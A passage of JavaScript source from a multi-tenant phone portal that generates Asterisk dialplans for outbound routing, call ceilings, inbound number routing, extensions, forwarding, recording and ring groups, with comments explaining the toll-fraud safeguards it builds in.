  // passing those patterns. Refusing here as well closes every such road at
  // once, including any added later. 911, 933, 988 and 711 are given entries
  // of their own that do exactly what the pattern did before, because
  // Asterisk prefers an exact number to a pattern: whatever route brings one
  // of them here, restriction does not touch it. The free community lines
  // below are untouched as they are in the tenant context. An account that
  // is not restricted gets exactly the lines it always had.
  if (tenant.calling_restricted) {
    for (const pattern of DIALLED_PATTERNS) {
      L.push(
        `exten => ${pattern},1,NoOp(Outbound \${EXTEN} for ${sanitize(tenant.name)} refused: calling is restricted on this account)`,
        ` same => n,Verbose(1,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) has calling restricted -- outbound \${EXTEN} refused)`,
        // As in the tenant context: early media, a recording, and 21 "call
        // rejected", so nothing is connected, billed or invited to redial.
        ' same => n,Progress()',
        ` same => n,Playback(${restrictedPrompt()},noanswer)`,
        ' same => n,Hangup(21)',
      );
    }
    for (const number of withPlus(NEVER_CHECKED)) dialled(number);
  } else {
    // The same exact entries on every other account, because every other
    // account has a gate that a number not starting +1 does not pass. Only an
    // account blocked for its daily limit used to be given them; on the rest,
    // 911 brought here by a menu or a forward met the international check.
    for (const number of withPlus(NEVER_CHECKED)) dialled(number);
    for (const pattern of DIALLED_PATTERNS) dialled(pattern);
  }

  // 211, 311, 511 and 811, which the tenant context sends here like any other
  // outside call. They need entries of their own because the body above
  // would refuse them: with international dialling off -- the default -- its
  // gate sends anything that does not begin +1 to `intl`, and "211" does not.
  // Nor is there anything to normalise; the carrier takes them as dialled.
  // The ceiling still applies, as it does to every call that is not 911, 988
  // or 711.
  for (const s of SERVICE_NUMBERS.filter((x) => x.handling === 'through')) {
    L.push(
      `exten => ${s.number},1,Set(DIALNUM=\${EXTEN})`,
      ` same => n,NoOp(Outbound \${DIALNUM} for ${sanitize(tenant.name)} via ${id})`,
      ...dnoLines(dno),
      ` same => n,Set(GROUP(outbound)=tenant-${tenant.id})`,
      ` same => n,GotoIf($[\${GROUP_COUNT(tenant-${tenant.id}@outbound)} > ${cap.ceiling}]?ceiling,1)`,
      ` same => n,Dial(PJSIP/\${DIALNUM}@${id},60,\${DIALOPTS})`,
      ' same => n,NoOp(Outbound ended: ${DIALSTATUS})',
      ' same => n,Hangup()',
    );
  }

  L.push(
    '',
    `; ${cap.reason}`,
    `exten => ceiling,1,NoOp(Outbound ceiling of ${cap.ceiling} reached for ${sanitize(tenant.name)})`,
    keepDialled('${DIALNUM}'),
    // Loud on purpose. Hitting this is either fraud in progress or a ceiling
    // set too low, and both want somebody looking at it today -- a refusal
    // that only shows up as a customer complaint is how the limit gets
    // switched off entirely instead of corrected.
    ` same => n,Verbose(0,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) hit its outbound ` +
      `ceiling of ${cap.ceiling} simultaneous calls dialling \${DIALNUM} -- ${cap.reason})`,
    // And tell the portal, which is the half that reaches a person.
    //
    // A UserEvent over AMI rather than CURL() or System() from the dialplan:
    // those block the channel on a network round trip while somebody is
    // waiting to hear something, and they would need portal credentials
    // sitting in a generated config file. This costs the channel nothing and
    // the portal is already listening -- see the UserEvent case in #onEvent.
    //
    // What is carried is what an investigation needs: which account, what it
    // was dialling, which line placed it and what it was presenting. The
    // number and the endpoint together are what separate a compromised
    // extension from an account that has grown into its ceiling.
    ` same => n,UserEvent(OutboundCeiling,Tenant: ${tenant.id},Ceiling: ${cap.ceiling},` +
      'Dialled: ${DIALNUM},CallerID: ${CALLERID(num)},Endpoint: ${CHANNEL(endpoint)})',
    // 34, "no circuit available": congestion. The caller hears fast busy,
    // which is what running out of lines has always sounded like, and any
    // retry logic upstream treats it as temporary rather than as a bad
    // number worth giving up on.
    ' same => n,Congestion(5)',
    ' same => n,Hangup(34)',
    '',
  );

  if (dno) L.push(...dnoRefusal(tenant));
  if (spendBlocked(tenant)) {
    L.push(...refusalLines(tenant, 'spend', 'calls to outside numbers are stopped until somebody lifts the daily-limit block', stoppedPrompt()));
  }
  if (!internationalAllowed(tenant)) {
    L.push(...refusalLines(tenant, 'intl', tollBlocked(tenant)
      ? 'international dialling is blocked until somebody lifts the daily-limit block'
      : 'international dialling is not enabled for this account'));
  }
  if (!premiumAllowed(tenant)) {
    L.push(...refusalLines(tenant, 'premium', tollBlocked(tenant)
      ? 'premium-rate dialling is blocked until somebody lifts the daily-limit block'
      : 'premium-rate dialling is not enabled for this account'));
  }
  if (dialFormat() === 'raw') L.push(...refusalLines(tenant, 'malformed', 'that is not a phone number'));
  return L;
}

/**
 * The shared entry point every tenant context jumps into.
 *
 * It does the two things that are the same for everybody -- carry the
 * recording options, and work out whose call this is -- then hands over to
 * that account's own context. The account comes from the channel's
 * accountcode, which the endpoint stamps and which survives the Goto.
 *
 * Platform-wide like from-pstn, because one context cannot live in each
 * tenant's file while every tenant's file jumps to it.
 */
function renderOutboundUnguarded() {
  const tenants = db
    // Whole rows, not id and name.
    //
    // renderOutboundForTenant reads three things off the tenant now -- the
    // outbound ceiling's max_channels, and the two dial permissions -- and a
    // projection that predates all of them handed each one `undefined`. The
    // ceiling silently ignored a configured max_channels, and an account with
    // international switched on still had the block generated into its
    // context. Both failures are of the kind that look like the feature not
    // working and give no clue that the row simply never carried the column.
    .prepare(`SELECT * FROM tenants WHERE status != 'cancelled' ORDER BY id`)
    .all();

  const dispatch = () => [
    ' same => n,Set(DIALOPTS=${REC_TOUCH_OPT}${IF($["${REC_ANNOUNCE}"!=""]?A(${REC_ANNOUNCE}))})',
    // No accountcode means the channel did not come from an endpoint this
    // portal generated. Refusing beats guessing an account and billing them.
    ' same => n,GotoIf($["${CHANNEL(accountcode)}" = ""]?unknown,1)',
    ' same => n,Goto(outbound-${CHANNEL(accountcode)},${EXTEN},1)',
  ];

  const L = [
    '; ---- outbound -- generated by the Skyway portal, do not edit by hand',
    `; ${new Date().toISOString()}`,
    ';',
    '; Every tenant context ends its outbound patterns with Goto(outbound,...).',
    '; This dispatches to the account that placed the call, so each one leaves',
    '; by its own carrier trunk. Regenerate whenever a trunk changes:',
    ';   curl -H "Authorization: Bearer $TOKEN" \\',
    ';        $PORTAL/api/system/config/outbound > /etc/asterisk/extensions.d/outbound.conf',
    ';',
    `; Numbers are sent as ${dialFormat() === 'raw' ? 'dialled (OUTBOUND_DIAL_FORMAT=raw)' : '+E.164'}.`,
    '',
    '[outbound]',
  ];

  for (const pattern of DIALLED_PATTERNS) {
    L.push(
      `exten => ${pattern},1,NoOp(Outbound \${EXTEN} from \${CHANNEL(endpoint)} for \${CHANNEL(accountcode)})`,
      ...dispatch(),
    );
  }
  L.push(
    '',
    'exten => unknown,1,NoOp(Outbound call with no account -- refused)',
    ' same => n,Verbose(1,Skyway: outbound ${EXTEN} from ${CHANNEL(endpoint)} has no accountcode -- refused)',
    ' same => n,Hangup(38)',
    '',
  );

  // A loop, not a spread: a long list spread into push() runs out of stack.
  for (const line of renderDnoList()) L.push(line);

  // One per account, so a Goto can never land in a context that is not there.
  for (const t of tenants) L.push(...renderOutboundForTenant(t));
  if (!tenants.length) L.push('; No active accounts yet -- nothing to route.', '');

  return L.join('\n') + '\n';
}

/**
 * Renders the `from-pstn` entry context: every DID on the platform, routed to
 * the tenant that owns it.
 *
 * The sample in deploy/asterisk resolves this with func_odbc, looking the
 * dialled number up in the portal's database as the call arrives. That is the
 * better arrangement and it needs ODBC, which a file-based install
 * deliberately does not have -- so without this, a deployment that follows the
 * "start with generated files" advice has no way for an inbound call to find
 * its tenant. Refetch it when numbers are added or reassigned, the same as the
 * per-tenant files.
 *
 * **Explicit numbers, never a pattern.** The obvious shortcut -- include every
 * tenant context in from-pstn and let the DID match wherever it lives -- also
 * hands the carrier each tenant's internal extensions and, worse, their
 * outbound patterns. `_NXXNXXXXXX` from the outside would match, dial back out
 * through the trunk, and bill the account for it. That is toll fraud with the
 * front door held open.
 */
function renderFromPstnUnguarded() {
  const dids = db
    .prepare(
      `SELECT d.e164, d.label, d.tenant_id, t.name AS tenant_name
         FROM dids d
         JOIN tenants t ON t.id = d.tenant_id
        WHERE d.status = 'active' AND t.status != 'cancelled'
        ORDER BY t.name, d.e164`,
    )
    .all();

  const L = [
    '; ---- from-pstn -- generated by the Skyway portal, do not edit by hand',
    `; ${new Date().toISOString()}`,
    ';',
    '; Point your carrier trunk endpoints at this context. Regenerate whenever',
    '; a number is added, removed or moved between accounts:',
    ';   curl -H "Authorization: Bearer $TOKEN" \\',
    ';        $PORTAL/api/system/config/from-pstn > /etc/asterisk/extensions.d/from-pstn.conf',
    '',
    '[from-pstn]',
  ];

  let lastTenant = null;
  for (const d of dids) {
    if (d.tenant_id !== lastTenant) {
      L.push(`; ---- ${sanitize(d.tenant_name)} (tenant-${d.tenant_id})`);
      lastTenant = d.tenant_id;
    }
    // Carriers disagree about how a called number is presented -- +E.164, 11
    // digits, or 10 -- and the one that does not match is an inbound call that
    // reaches the "not in service" prompt while the portal shows the number as
    // routed. Every form is accepted; all of them enter the tenant context as
    // the canonical number the per-tenant file was generated with.
    for (const form of didForms(d.e164)) {
      // Whose call this is, stamped before the handoff. An inbound call
      // arrives on the carrier's trunk endpoint, which is hand-managed and
      // carries no accountcode of its own -- so unlike a call from a handset
      // there is nothing on the channel yet saying which account it belongs
      // to. Without this line every inbound call is attributed by context
      // alone, and any that ends up somewhere other than the tenant context
      // -- a call forwarded back out, say -- is lost.
      L.push(
        `exten => ${form},1,Set(CHANNEL(accountcode)=tenant-${d.tenant_id})`,
        ` same => n,Goto(tenant-${d.tenant_id},${d.e164},1)`,
      );
    }
  }

  if (!dids.length) L.push('; no numbers are assigned to an account yet');

  L.push(
    '',
    '; Anything else: a number the carrier sends that this platform does not',
    '; know about. Answered and told, rather than left ringing.',
    'exten => _X.,1,NoOp(Inbound ${EXTEN} matches no DID on this platform)',
    ' same => n,Playback(ss-noservice)',
    ' same => n,Hangup()',
    '',
  );

  // Nothing should ever arrive *from* the speech agent unbidden -- it only
  // answers calls the switch places to it -- so an INVITE from its address
  // lands here, where there is nothing to reach. Here because the agent's
  // endpoint is the platform's, one for every account: written in each
  // account's file, the switch read one section several times over.
  if (aiProvider().configured) {
    L.push(
      '[ai-agent-inbound]',
      '; the speech agent never originates calls; anything arriving here is unexpected',
      'exten => _.,1,NoOp(WARNING unexpected inbound call from the AI agent to ${EXTEN})',
      ' same => n,Hangup()',
      '',
    );
  }
  L.push(...renderPauseKey());
  return L.join('\n');
}

/** The ways a carrier might present one North American number. */
function didForms(e164) {
  const forms = [e164];
  const m = /^\+1(\d{10})$/.exec(e164);
  if (m) forms.push(`1${m[1]}`, m[1]);
  return forms;
}

/** Renders the tenant's dialplan context: extensions, groups, queues, IVRs, DIDs. */
function renderDialplanUnguarded(tenantId) {
  const tenant = db.prepare('SELECT * FROM tenants WHERE id=?').get(tenantId);
  if (!tenant) return '';
  // The holder's login status rides along, because service is derived, not
  // stored: a line carries calls only while it is active *and* the person
  // holding it is. Disabling a login is how somebody is switched off without
  // touching their rows, and re-enabling it restores everything instantly --
  // there is no cascade that could be half-applied or forgotten.
  const exts = db
    .prepare(
      `SELECT e.*, u.status AS holder_status
         FROM extensions e
         LEFT JOIN users u ON u.id = e.user_id
        WHERE e.tenant_id = ? ORDER BY e.number`,
    )
    .all(tenantId);
  const groups = db.prepare('SELECT * FROM ring_groups WHERE tenant_id=?').all(tenantId);
  const queues = db.prepare('SELECT * FROM queues WHERE tenant_id=?').all(tenantId);
  // Which lines have an app on them, asked once and read by the extension
  // block, the ring groups, the queues and the wake context they all call
  // into. See appLines.
  const appOnLine = appLines(tenantId);
  const agentsOfQueue = db.prepare(
    `SELECT e.number FROM queue_members m
       JOIN extensions e ON e.id = m.extension_id
      WHERE m.queue_id = ? AND e.status = 'active'
      ORDER BY m.position, e.number`,
  );
  const queueMembers = (queueId) => agentsOfQueue.all(queueId).map((r) => String(r.number));
  const ivrs = db.prepare('SELECT * FROM ivrs WHERE tenant_id=?').all(tenantId);
  const bots = db
    .prepare("SELECT * FROM ai_receptionists WHERE tenant_id=? AND status='active'")
    .all(tenantId);
  const dids = db.prepare('SELECT * FROM dids WHERE tenant_id=?').all(tenantId);

  // The name through sanitize(), as on every other section header here. On
  // this line the comment is not a line of its own, so the tripwire reads it
  // -- and a company called "Acme Phone System (HQ)" froze the account's
  // whole dialplan, calls never reaching a newly signed-in app.
  const L = [`[tenant-${tenant.id}]  ; ${sanitize(tenant.name)}`, `; generated ${new Date().toISOString()}`, ''];

  // First in the context, so nothing that follows can shadow it.
  L.push(...renderEmergency(tenant));
  // And 988 and 711 beside it, for the same reason. An extension the account
  // numbered 988 before that was refused is still rendered below; priority 1
  // of this entry is the one Asterisk keeps, because it is the one it reads
  // first.
  L.push(...renderAlwaysConnected(tenant));

  // Every active device on the extension rings at once, so a desk phone, a
  // softphone and the app behave as one person rather than places to try in
  // turn -- all but an app whose own Do Not Disturb is on. See ringable,
  // which every row below goes through.
  const devicesFor = db.prepare(
    // The holder filter matters on a *shared* line: the line itself has no
    // holder, but a handset on it assigned to a disabled login must not ring
    // -- that handset's person has no service, wherever the phone sits.
    `SELECT d.id, ${ringColumns()} FROM devices d
       LEFT JOIN users u ON u.id = d.user_id
      WHERE (d.extension_id = ? OR d.hotdesk_extension_id = ?) AND d.status = 'active'
        AND (d.user_id IS NULL OR u.status = 'active')
      ORDER BY d.id`,
  );

  const recordingSettings = settingsFor(tenant.id);
  // Whether recording is in play *anywhere* on the account, not whether this
  // line records.
  //
  // On an internal call the policy that applies is the caller's, so the
  // extension being dialled cannot decide whether to consult it -- a line
  // that never records still has to run the gosub, because the person
  // ringing it may. The rec-<tenant> context is the single place that
  // decides, and it returns an empty REC_FILE when the answer is no.
  //
  // One-touch counts here too: an account that records nothing automatically
  // but lets people record a call as it happens still needs the gosub, or
  // there is nowhere for the touch variables to be set.
  const anyRecording = exts.some(
    (e) =>
      policyFor(e, recordingSettings) !== 'off' || onDemandAllowed(e, recordingSettings),
  );

  const mailboxes = new Map(
    db
      .prepare(
        `SELECT * FROM voicemail_boxes
          WHERE tenant_id = ? AND status = 'active' AND extension_id IS NOT NULL`,
      )
      .all(tenant.id)
      .map((b) => [b.extension_id, b]),
  );

  L.push(...renderVoicemailAccess(tenant));

  // What a test phone may call, gathered on the way past each line, so that it
  // rings exactly the phones the line does. Null without one.
  const callable = hasTestPhones(tenant.id) ? testCallable(tenant.id) : null;
  const testLines = [];

  for (const e of exts) {
    const onLine = ringable(devicesFor.all(e.id, e.id));
    const targets = onLine.map((d) => `PJSIP/${d.sip_username}`);
    // Whether anything on this line is an app that may be asleep. See
    // renderMobileWake: a suspended app has no registration to send an INVITE
    // to, so it has to be woken before the call is dialled at it.
    const hasApp = onLine.some((d) => d.kind === 'mobile');
    // Beside a desk phone the app is dialled through its own leg, which waits
    // for it, so the desk phone rings at once rather than after the wake --
    // see renderAppLegs. Only while the switch can wake an app at all;
    // without push, an app rings when it happens to be registered.
    const besideHandset = hasApp && onLine.some((d) => d.kind !== 'mobile' && !isTestPhone(d)) && wakingApps();
    const ringTargets = besideHandset
      ? onLine.map((d) => (d.kind === 'mobile' ? `Local/${d.id}@${APP_LEG(tenant.id)}` : `PJSIP/${d.sip_username}`))
      : targets;
    L.push(`exten => ${e.number},1,NoOp(${sanitize(e.display_name)})`);

    // A line out of service -- disabled itself, or held by a disabled login.
    // Rendered as an audible stub rather than left out, and that is not
    // politeness: an internal caller dialling a number the context does not
    // define can fall through to a pattern, and the patterns that live in a
    // tenant context dial out through the account's trunk. The one thing a
    // dark line must never become is a way to place calls.
    //
    // These lines used to render normally whatever their status said, which
    // made "disabled" a fact the portal recorded and the switch ignored.
    const dark =
      e.status !== 'active'
        ? 'the line is disabled'
        : e.holder_status && e.holder_status !== 'active'
          ? "its holder's login is disabled"
          : null;
    if (dark) {
      L.push(
        ` same => n,NoOp(out of service -- ${dark})`,
        ' same => n,Playback(ss-noservice)',
        ' same => n,Hangup()',
        '',
      );
      continue;
    }

    // An extension pointed at a group, a queue, a menu, a mailbox or an
    // outside number is finished here: none of what follows -- do-not-disturb,
    // recording, ringing handsets, falling into a mailbox -- belongs to a
    // number that is really a signpost to somewhere else.
    const landing = assignedTarget(tenant, e);
    if (landing) {
      L.push(...landing, ' same => n,Hangup()', '');
      continue;
    }

    // A fax line carries fax, not speech, and the differences are not
    // cosmetic. MixMonitor puts itself in the media path, which is enough to
    // break a T.38 negotiation -- so a recorded fax line is a fax line that
    // does not work. Voicemail is no better: a caller who reaches it hears
    // tones, and the mailbox collects a minute of them per call.
    if (e.kind === 'fax') {
      L.push(
        ' same => n,Set(FAXOPT(ecm)=yes)',
        targets.length
          ? `${legsFor()}\n same => n,Dial(${targets.join('&')},30,${REDIRECT_WATCH(tenant.id)})`
          : ` same => n,NoOp(no fax adapter registered for ${e.number})`,
        ' same => n,Hangup()',
        '',
      );
      continue;
    }
    // Overhead paging. The adapter answers rather than rings, so the call has
    // to be answered here first -- a one-way announcement into a room has no
    // far end to negotiate with, and dialling it like a handset gives ringback
    // to somebody who expected to be talking to the warehouse.
    //
    // The auto-answer headers are what tell the adapter to pick up, and they
    // go on the adapter's leg via b() rather than on the caller's -- see
    // renderPageHeaders, which is also why they are no longer SIPAddHeader.
    if (e.kind === 'paging') {
      L.push(
        // Answered here so the talk path is open the instant the adapter
        // picks up, rather than the pager hearing a moment of nothing.
        ' same => n,Answer()',
        ...(targets.length
          ? [legsFor(), ` same => n,Dial(${targets.join('&')},30,b(${PAGE_HEADERS(tenant.id)}^s^1))`]
          : [` same => n,NoOp(no paging adapter registered for ${e.number})`]),
        ' same => n,Hangup()',
        '',
      );
      continue;
    }

    if (callable?.has(String(e.number))) {
      testLines.push({ number: e.number, ringing: e.dnd ? [] : ringTargets, wake: !e.dnd && hasApp && wakingApps() });
    }

    // Do-not-disturb: straight to the mailbox without ringing anything.
    if (e.dnd) L.push(` same => n,Goto(${VM_LINE(tenant.id, e.number)},s,1)`);
    // Dial rather than Goto here, unlike the case above: what follows this
    // line is where the call goes when the forward does not answer, and a
    // Goto would never come back to it. Dialled straight at the account's
    // trunk, since [outbound] is a context and not an endpoint.
    //
    // Not on an account whose calling is restricted for non-payment: a
    // forward is an outside call the account pays for, and any user can set
    // one from the app, so leaving it would be a way to dial out past the
    // restriction (ring your own extension, have it forward). The call rings
    // the extension instead, and goes to its voicemail as any unanswered call
    // does, so the person who rang in still reaches somebody.
    if (e.call_forward && tenant.calling_restricted) {
      L.push(` same => n,NoOp(${e.number} forwards to ${sanitize(e.call_forward)}, not followed: calling is restricted on this account)`);
    } else if (e.call_forward) {
      // An outside number through fwdout -- the line's caller ID, the
      // account's outbound ceiling and permissions -- and a number on the
      // account as a hop there. Anything else is refused. It used to be
      // dialled straight at the trunk whatever it was, so a stored 911 or
      // 9011... went to the carrier past every check. See alwaysForward.
      L.push(...alwaysForward(tenant, e));
    }
    if (anyRecording) {
      // A call reaching an extension is inbound when it came off a DID and
      // internal when it came from another handset. The DID block sets the
      // variable; anything else defaults to internal.
      //
      // Which *line* the policy comes from is the caller's on an internal
      // call and this one's on an inbound one -- the recording belongs to
      // whoever's policy started it, and on an internal call that is the
      // person who picked up the phone and dialled. Deciding it here keeps
      // the dialplan and the indexer agreeing on whose recording it is; see
      // resolveExtension() in services/recording-store.js.
      L.push(
        ' same => n,Set(REC_LINE=${IF($["${CALL_DIRECTION}"="inbound"]?' +
          '${EXTEN}:${CALLERID(num)})})',
        ` same => n,Gosub(rec-${tenant.id},\${REC_LINE},1(\${IF($["\${CALL_DIRECTION}"=""]?internal:\${CALL_DIRECTION})}))`,
        ...startRecording(recordingSettings),
      );
    }
    // Wake any app on this line before dialling at it, and only here: after
    // do-not-disturb and after a forward that answered, both of which end the
    // call without ever reaching a handset. Waking a phone for a call that is
    // not going to ring it is a notification somebody has to dismiss for
    // nothing.
    if (hasApp && targets.length && wakingApps()) L.push(wakeMobile(tenant));
    // Forwarding on busy, no answer or unavailable, find-me and simultaneous
    // ring (services/forward-dialplan.js). Null for a line that uses none of
    // them, whose block is then exactly what it always was.
    const fwd = forwardPlan(tenant, e);
    if (fwd) L.push(...fwd.setup);
    const dialTargets = [...ringTargets, ...(fwd?.extraTargets ?? [])].join('&');
    if (targets.length) {
      // Who may transfer this call, decided per call rather than baked in.
      //
      //   t  the *called* party -- the person at this desk. Always: answering
      //      and passing a caller on is the job.
      //   T  the *calling* party. Only when the caller is one of us.
      //
      // This was `tT` for every call, and that is a toll-fraud hole rather
      // than a permissive setting. Asterisk's built-in blindxfer (#) and
      // atxfer (*2) are live whenever T is given, so an outside caller who
      // reached any extension -- by dialling the company's published number --
      // could press # and send the call anywhere: placed on the account's
      // trunk, presented as the account, billed to the account. The same care
      // was already taken with the one-touch recording key, whose comment says
      // "an outside caller is never given it"; transfer was missed.
      //
      // Internal calls keep both. CALL_DIRECTION is empty on a staff-to-staff
      // call and `inbound` on anything that arrived from a DID, a queue or a
      // menu.
      const xfer = '${IF($["${CALL_DIRECTION}"="inbound"]?t:tT)}';
      // A decline on any of these phones ends the ringing on all of them and
      // goes where an unanswered call goes -- the `declined` label below.
      L.push(...declineAware(tenant, e.number));
      if (anyRecording) {
        // A() announces to the party being called, who has not heard the
        // notice played to the caller. Read from the variable rather than
        // baked in, so a call the policy did not actually record is not
        // announced as though it had been.
        //
        // REC_TOUCH_OPT is the x or X that offers the one-touch key, and is
        // empty on a call that is already being recorded or on a line that
        // may not. Both come out of the rec-<tenant> gosub above.
        // `r` first: the caller hears ringing while the handsets ring, even
        // when their channel was answered before it got here -- a menu, a
        // recording notice, a queue that overflowed. Without it that caller
        // heard silence until somebody picked up, and silence reads as a
        // dead line. On an unanswered channel it changes nothing audible.
        L.push(
          ` same => n,Set(DIALOPTS=r${xfer}\${REC_TOUCH_OPT}b(qospre-${tenant.id}^s^1)\${IF($["\${REC_ANNOUNCE}"!=""]?A(\${REC_ANNOUNCE}))})`,
          ` same => n,Dial(${dialTargets},${ringTime(e)},\${DIALOPTS})`,
        );
      } else {
        // b() runs on the *called* channel before it is answered, which is
        // the only hook that reaches the handset's own leg -- and that leg is
        // the one that answers "which phone is bad".
        L.push(
          ` same => n,Dial(${dialTargets},${ringTime(e)},r${xfer}b(qospre-${tenant.id}^s^1))`,
        );
      }
    } else {
      // A line with no device cannot ring anywhere. Straight to voicemail is
      // the honest outcome; silence would look like a broken switch.
      //
      // For a virtual line that is the design rather than a gap, and the log
      // should not call it a fault -- somebody reading it at 2am should not
      // go looking for a handset that was never meant to exist.
      L.push(
        e.kind === 'virtual'
          ? ` same => n,NoOp(virtual line ${e.number} -- no handset by design)`
          : ` same => n,NoOp(no device registered for ${e.number})`,
      );
      if (fwd) L.push(...fwd.noDevices);
    }
    if (fwd && targets.length) L.push(...fwd.after);
    // `u` is the unavailable greeting -- the phone rang and nobody picked
    // up, which is what "unavailable" means. A line with voicemail enabled
    // but no mailbox row would have sent the caller to a mailbox that does
    // not exist, so the mailbox is what is checked, not the flag.
    //
    // `declined` is where a decline on any of the line's phones lands (see
    // renderDeclined): the same mailbox an unanswered call reaches, or, on a
    // line without one, the hang-up. Labelled only when there was a Dial to
    // decline.
    // On a line with forwarding the label is in the forwarding block, which
    // sends a busy or declining phone's caller to the busy forward first.
    const declined = targets.length && !fwd?.ownsDeclined ? '(declined)' : '';
    if (mailboxes.has(e.id)) {
      L.push(` same => n${declined},VoiceMail(${mailboxes.get(e.id).mailbox}@tenant-${tenant.id},u)`, ' same => n,Hangup()', '');
    } else {
      L.push(` same => n${declined},Hangup()`, '');
    }
  }

  for (const g of groups) {
    const memberNumbers = storedNumbers(g.members);
    const options = safeJson(g.options).filter((o) => o && o.digit !== undefined && o.digit !== '');
    // The mailbox numbered like the group. Its name recording is the
    // announcement, and everything below that plays to the caller before the
    // phones ring comes from it -- see services/ring-groups.js.
    const ownBox = groupMailbox(g);
    const announced = ownBox && ownBox.status === 'active';
    const menu = announced && options.length > 0;

    L.push(
      `exten => ${g.number},1,NoOp(Ring group ${sanitize(g.name)})`,
      // Counted here rather than in the fallback: reaching a group at all is
      // the hop. A group that rings and is answered has not looped.
      countHop(tenant),
      /*
       * What became of this call, kept per group and settled at hangup.
       *
       * Suffixed with the group's id rather than shared, because a caller can
       * pass through two groups -- a menu key on this one sends them to
       * another -- and each one's hangup handler has to report its own visit,
       * not whichever group touched the variables last.
       *
       * "abandoned" until something says otherwise. Every path that leaves
       * the group on purpose writes its own outcome before it goes; the only
       * way to reach hangup still reading abandoned is the caller putting the
       * phone down first -- during the announcement, the ringing, the hold,
       * or, as the handler works out from DIALSTATUS, the conversation.
       */
      ` same => n,Set(RGSTART_${g.id}=\${EPOCH})`,
      ` same => n,Set(RGOUTCOME_${g.id}=abandoned)`,
      ` same => n,Set(RGAGENT_${g.id}=)`,
      // The handler is the only code that runs on every way a call can end.
      // Nothing after a Dial runs once it has connected: without the g
      // option Asterisk hangs the caller up when the member does, so a line
      // placed after Dial to note who answered runs only when nobody did.
      ` same => n,Set(CHANNEL(hangup_handler_push)=rg-done-${g.id},s,1)`,
      // `r`: the caller hears ringing while the phones ring, whatever state
      // their channel is in. Without it a caller whose channel was already
      // answered -- by a menu, an announcement, a recording notice -- heard
      // silence until somebody picked up, and silence on a phone line reads
      // as a dead call. On a channel not yet answered it costs nothing: the
      // 180 goes out as it would have anyway.
      //
      // b(declpre): each member's leg watches for a decline, which sends the
      // caller to this group's fallback -- see renderDeclined.
      ` same => n,Set(RGOPTS=rb(declpre-${tenant.id}^s^1))`,
    );

    if (announced) {
      // The announcement is the mailbox's own name recording, found at call
      // time rather than at generation: somebody records it from a handset
      // this afternoon and the next caller hears it, without a sync. The
      // path is the switch's, through ASTSPOOLDIR, wherever the portal has
      // the same folder mounted.
      L.push(
        ` same => n,Set(RGANNOUNCE_${g.id}=\${ASTSPOOLDIR}/voicemail/tenant-${tenant.id}/${ownBox.mailbox}/greet)`,
      );
      if (menu) {
        // A menu is only a menu once the announcement exists. Until it is
        // recorded the keys are a secret nobody has been told, and answering
        // into the menu context meant the caller sat through the whole menu
        // timeout in silence -- five seconds of dead air after pressing a key
        // on the IVR, which reads as no ringback, or as a dead call -- and
        // only then heard the phones ring. So with no recording the group
        // rings at once, exactly as it would with no menu at all; the moment
        // the announcement is recorded the menu is live, without a sync.
        L.push(
          ` same => n,GotoIf($[\${STAT(e,\${RGANNOUNCE_${g.id}}.wav)} = 0]?ring)`,
          ' same => n,Answer()',
          ` same => n,Goto(rg-menu-${g.id},s,1)`,
        );
      } else {
        L.push(
          ` same => n,GotoIf($[\${STAT(e,\${RGANNOUNCE_${g.id}}.wav)} = 0]?ring)`,
          ' same => n,Answer()',
          ` same => n,Playback(\${RGANNOUNCE_${g.id}})`,
        );
      }
    }
    // Where the menu comes back to, and where a call with no announcement
    // recorded skips straight to. Only a label when one of those jumps to it:
    // a group with no mailbox has neither, and a label nothing reaches is read
    // later as a path a caller took.
    if (announced) L.push(` same => n(ring),NoOp(ringing ${sanitize(g.name)})`);

    // Who is actually in the group *right now*.
    //
    // The membership list is what somebody configured; signing out is what
    // they did at half past four because they are going home. Both have to be
    // consulted, and the second one lives in Asterisk's own database so it
    // survives a reload of this file -- a sign-out that a config sync undid
    // would be worse than no sign-out at all.
    //
    // Built as a string rather than filtered here, because this file is
    // written minutes or hours before the call arrives.
    const wrapUp = Number(g.wrap_up_seconds) || 0;
    const maxWaiting = Number(g.max_waiting) || 0;
    const bounded = g.ring_timeout_enabled !== 0;
    // Holding needs somebody to eventually hold *for*. A group with no members
    // never becomes available, so a caller put on hold there would listen to
    // music until the timeout and then land where they would have landed
    // immediately -- and with the timeout off, forever.
    const holding = maxWaiting > 0 && memberNumbers.length > 0;
    // The hold music is re-entered every retry, so the interval is how long a
    // waiting caller listens before the members are tried again. Short enough
    // that a freed-up phone rings promptly, long enough not to hammer a fleet
    // of handsets every second.
    const RETRY = 10;

    // Wake any app in this group before its handsets are dialled.
    //
    // Here rather than at the top of the group, so a caller who presses a key
    // on the announcement menu and goes somewhere else has not woken five
    // phones on the way past -- and outside the retry label below, so a
    // caller held for a busy group wakes them once rather than every ten
    // seconds. The group's own number is the EXTEN here, which is the entry
    // wakeEntry generated for it.
    if (wakingApps() && appsAmong(appOnLine, memberNumbers).length) L.push(wakeMobile(tenant));

    if (bounded) {
      // One deadline for the whole visit rather than one per ring cycle.
      //
      // When nothing is held this is the same as before -- a single Dial with
      // ring_time on it. Once callers can wait and be retried, "ring for 20
      // seconds" has to mean something about the caller's experience rather
      // than about one attempt, or a busy group would hold somebody for an
      // hour in 20-second slices and never reach the fallback.
      L.push(` same => n,Set(RGEND=$[\${EPOCH} + ${g.ring_time}])`);
    }

    // The furthest ahead a wrap-up rest can legitimately reach: it is written
    // as EPOCH + wrap_up_seconds at the end of a call, so from now its expiry
    // is at most wrap_up_seconds away. Anything further out was written
    // against a clock that was wrong -- a switch that came up before NTP set
    // the time stamps a rest a year in the future, and it never arrives, so
    // the member is skipped on every call forever and the group rings nobody.
    // A generous margin over the configured seconds, because the write and
    // this read are on the same clock and only drift matters here; past this
    // ceiling the value is nonsense and ignored, which lets a bad entry heal
    // itself on the next call rather than needing a database deltree by hand.
    if (wrapUp) {
      L.push(` same => n,Set(RGWRAPMAX=$[\${EPOCH} + ${wrapUp} + 5])`);
    }

    // Labelled only where something comes back to it. Without holding the
    // list is built once and never rebuilt, and a label nothing jumps to is
    // read later as a path a caller took.
    L.push(holding ? ' same => n(try),Set(GRPTARGETS=)' : ' same => n,Set(GRPTARGETS=)');
    for (const m of memberNumbers) {
      // The member's handsets, all of them -- see lineDevices. This used to
      // dial an endpoint named after the extension, which exists on no real
      // account, and a group of five phones rang none of them.
      const chan = lineTargets(tenant.id, m);
      if (!chan) {
